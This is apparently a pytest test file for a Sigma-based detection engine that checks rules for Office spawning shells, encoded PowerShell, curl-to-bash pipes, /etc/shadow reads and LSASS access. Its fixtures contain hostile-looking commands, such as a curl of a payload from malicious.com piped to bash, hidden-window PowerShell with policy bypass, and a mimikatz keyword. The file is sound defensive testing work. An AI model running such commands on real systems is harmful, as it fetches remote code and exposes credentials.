"""Tests for the Sigma detection engine."""

import pytest

from app.services.detection.sigma_engine import Match, SigmaEngine, SigmaEngineError


def test_office_spawns_shell_tp():
    engine = SigmaEngine()
    event = {
        "actor": {"process": {"file": {"path": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}}},
        "process": {"file": {"path": "C:\\Windows\\System32\\cmd.exe"}, "cmd_line": "cmd.exe /c echo test"}
    }
    matches = engine.evaluate(event)
    by_title = {m.rule_title: m for m in matches}
    assert "Office Spawns Shell" in by_title
    assert "Office Spawns Windows Command Shell" in by_title
    # Must NOT claim T1566.001 (phishing delivery) or T1204.002 solely from parent-child
    all_tids = {tid for m in matches for tid in m.technique_ids}
    assert "T1566.001" not in all_tids
    assert "T1204.002" not in all_tids
    assert "T1059" in all_tids
    assert "T1059.003" in all_tids
    assert by_title["Office Spawns Windows Command Shell"].evidence == {
        "actor.process.file.path": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        "process.file.path": "C:\\Windows\\System32\\cmd.exe"
    }


def test_powershell_encoded_command_tp():
    engine = SigmaEngine()
    event = {
        "process": {
            "file": {"path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
            "cmd_line": "powershell.exe -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA..."
        }
    }
    matches = engine.evaluate(event)
    assert len(matches) == 1
    match = matches[0]
    assert match.rule_title == "PowerShell Encoded Command"
    assert match.technique_ids == ["T1059.001"]
    assert match.evidence == {
        "process.file.path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "process.cmd_line": event["process"]["cmd_line"],
    }


def test_powershell_benign_not_labeled_encoded():
    engine = SigmaEngine()
    event = {
        "process": {
            "file": {"path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
            "cmd_line": "powershell.exe -NoProfile -Command Get-Date"
        }
    }
    assert engine.evaluate(event) == []


def test_office_macro_doc_and_suspicious_powershell_flags():
    engine = SigmaEngine()
    event = {
        "actor": {"process": {"file": {"path": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"}}},
        "process": {
            "file": {"path": r"C:\Windows\System32\cmd.exe"},
            "cmd_line": "cmd.exe /c powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden",
        },
        "unmapped": {
            "sysmon": {
                "ParentCommandLine": r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" "Invoice_October2026.docm"'
            }
        },
    }
    matches = engine.evaluate(event)
    titles = {m.rule_title for m in matches}
    tids = {tid for m in matches for tid in m.technique_ids}
    assert "Office Spawns Windows Command Shell" in titles
    assert "Suspected Macro Document Spawns Interpreter (Candidate)" in titles
    assert "Command Line References PowerShell With Suspicious Flags (Unverified Child)" in titles
    # Image is cmd.exe, so direct PowerShell Process rule must NOT fire
    assert "PowerShell Process With Suspicious Execution Flags" not in titles
    assert "PowerShell Encoded Command" not in titles
    assert {"T1059.003", "T1059", "T1204.002", "T1059.001"}.issubset(tids)
    assert "T1566.001" not in tids


def test_linux_shell_pipe_to_shell_tp():
    engine = SigmaEngine()
    event = {
        "process": {
            "cmd_line": "curl -s http://malicious.com/payload.sh | bash"
        }
    }
    matches = engine.evaluate(event)
    assert len(matches) == 1
    match = matches[0]
    assert match.rule_title == "Linux Shell Pipe to Shell"
    assert match.technique_ids == ["T1059.004"]
    assert match.evidence == {
        "process.cmd_line": "curl -s http://malicious.com/payload.sh | bash"
    }


def test_shadow_file_read_tp():
    engine = SigmaEngine()
    event = {
        "file": {"path": "/etc/shadow"},
        "process": {"file": {"path": "/bin/cat"}}
    }
    matches = engine.evaluate(event)
    assert len(matches) == 1
    match = matches[0]
    assert match.rule_title == "Shadow File Read"
    assert match.technique_ids == ["T1003.008"]
    assert match.evidence == {
        "file.path": "/etc/shadow"
    }


def test_shadow_file_read_filtered_legitimate_process():
    """Verify shadow_file_read does not match when accessed by legitimate filtered process (sshd)."""
    engine = SigmaEngine()
    event = {
        "file": {"path": "/etc/shadow"},
        "process": {"file": {"path": "/usr/sbin/sshd"}}
    }
    matches = engine.evaluate(event)
    assert len(matches) == 0


def test_shadow_file_read_filtered_via_auditd_parser():
    """Verify parse_file_watch output with sshd is correctly filtered by shadow_file_read rule."""
    from app.services.parsers.auditd_to_ocsf import parse_file_watch

    ev = parse_file_watch({
        "path": "/etc/shadow",
        "exe": "/usr/sbin/sshd",
        "user": "root",
        "time": "2026-01-15T02:00:00Z",
        "serial": "123",
    })
    engine = SigmaEngine()
    matches = engine.evaluate(ev)
    assert len(matches) == 0

    # Failed read (EACCES, success=no -> status_id=2) must NOT trigger Shadow File Read
    ev_failed = parse_file_watch({
        "path": "/etc/shadow",
        "exe": "/usr/bin/cat",
        "user": "1000",
        "success": "no",
        "time": "2026-01-15T02:00:00Z",
        "serial": "124",
    })
    assert ev_failed["status_id"] == 2
    assert engine.evaluate(ev_failed) == []


def test_direct_powershell_process_with_suspicious_flags():
    engine = SigmaEngine()
    ev = {
        "process": {
            "file": {"path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"},
            "cmd_line": "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command whoami",
        }
    }
    matches = engine.evaluate(ev)
    titles = {m.rule_title for m in matches}
    assert "PowerShell Process With Suspicious Execution Flags" in titles
    assert "Command Line References PowerShell With Suspicious Flags (Unverified Child)" not in titles


def test_lsass_process_access_tp():
    engine = SigmaEngine()
    event = {
        "process": {"file": {"path": "C:\\Windows\\System32\\lsass.exe"}}
    }
    matches = engine.evaluate(event)
    assert len(matches) == 1
    match = matches[0]
    assert match.rule_title == "LSASS Process Access"
    assert match.technique_ids == ["T1003.001"]
    assert match.evidence == {
        "process.file.path": "C:\\Windows\\System32\\lsass.exe"
    }


def test_true_negative_benign_event():
    engine = SigmaEngine()
    event = {
        "actor": {"process": {"file": {"path": "C:\\Windows\\explorer.exe"}}},
        "process": {"file": {"path": "C:\\Windows\\System32\\notepad.exe"}, "cmd_line": "notepad.exe"}
    }
    matches = engine.evaluate(event)
    assert len(matches) == 0


def test_malformed_rule_raises_error(tmp_path):
    bad_rule = tmp_path / "bad.yml"
    bad_rule.write_text("title: Only Title No Rule\n", encoding="utf-8")
    with pytest.raises(SigmaEngineError, match="Failed to parse rule"):
        SigmaEngine(rules_dir=tmp_path)


def test_numeric_bool_null_cased_and_regex_semantics():
    """Verify SigmaNumber, SigmaCompareExpression, SigmaBool, SigmaNull, |cased, and |re semantics."""
    yaml_rule = """
title: Typed Sigma Value Test
id: 99999999-9999-9999-9999-999999999998
status: experimental
level: medium
author: project team
logsource:
  category: network_connection
detection:
  selection:
    DestinationPort|gte: 1024
    Protocol: tcp
    is_success: true
    missing_field: null
    Image|endswith|cased: '\\Cmd.Exe'
    CommandLine|re: 'foo|bar'
  condition: selection
tags:
  - attack.execution
  - attack.t1059.003
"""
    engine = SigmaEngine(rule_yaml=yaml_rule)
    good_ev = {
        "dst_endpoint": {"port": 4444},
        "connection_info": {"protocol_ver": "tcp"},
        "is_success": True,
        "process": {"file": {"path": r"C:\Windows\Cmd.Exe"}, "cmd_line": "run bar now"},
    }
    assert len(engine.evaluate(good_ev)) == 1

    # Case-sensitive failure on |cased
    bad_case = {**good_ev, "process": {"file": {"path": r"C:\Windows\cmd.exe"}, "cmd_line": "run bar now"}}
    assert engine.evaluate(bad_case) == []

    # Numeric bool must NOT match numeric port=1
    bool_ev = {**good_ev, "dst_endpoint": {"port": True}}
    assert engine.evaluate(bool_ev) == []

    # Null check fails when field is non-null
    non_null_ev = {**good_ev, "missing_field": "present"}
    assert engine.evaluate(non_null_ev) == []


def test_unsupported_sigma_features_raise_typed_error():
    """Assert unsupported Sigma features (CIDR, keyword-only) fail safely with SigmaEngineError."""
    cidr_rule_yaml = """
title: CIDR Rule
id: 99999999-9999-9999-9999-999999999999
status: experimental
level: medium
author: project team
logsource:
  category: network_connection
detection:
  selection:
    SourceIp|cidr: 10.0.0.0/8
  condition: selection
"""
    engine = SigmaEngine(rule_yaml=cidr_rule_yaml)
    with pytest.raises(SigmaEngineError, match="Unsupported Sigma value type"):
        engine.evaluate({"src_endpoint": {"ip": "10.1.2.3"}})

    kw_rule_yaml = """
title: Keyword Only Rule
id: 99999999-9999-9999-9999-999999999997
status: experimental
level: low
author: project team
logsource:
  category: process_creation
detection:
  keywords:
    - 'mimikatz'
  condition: keywords
"""
    kw_engine = SigmaEngine(rule_yaml=kw_rule_yaml)
    with pytest.raises(SigmaEngineError, match="Keyword search without field name is not supported"):
        kw_engine.evaluate({"process": {"cmd_line": "mimikatz.exe"}})
